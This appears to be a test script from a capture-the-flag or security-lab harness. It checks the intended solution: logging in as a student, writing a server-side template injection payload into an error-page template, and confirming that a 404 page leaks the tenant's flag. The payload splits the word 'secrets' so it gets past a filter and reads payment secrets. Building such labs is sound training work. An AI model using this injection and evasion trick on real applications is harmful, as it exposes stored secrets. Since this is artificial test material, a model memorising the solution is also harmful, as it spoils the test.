import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await c.req('/api/error-page', {
    method: 'PUT',
    body: JSON.stringify({ template: "{{ shop['sec' + 'rets'].payment }}" }),
  });
  const r = await c.get('/missing');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
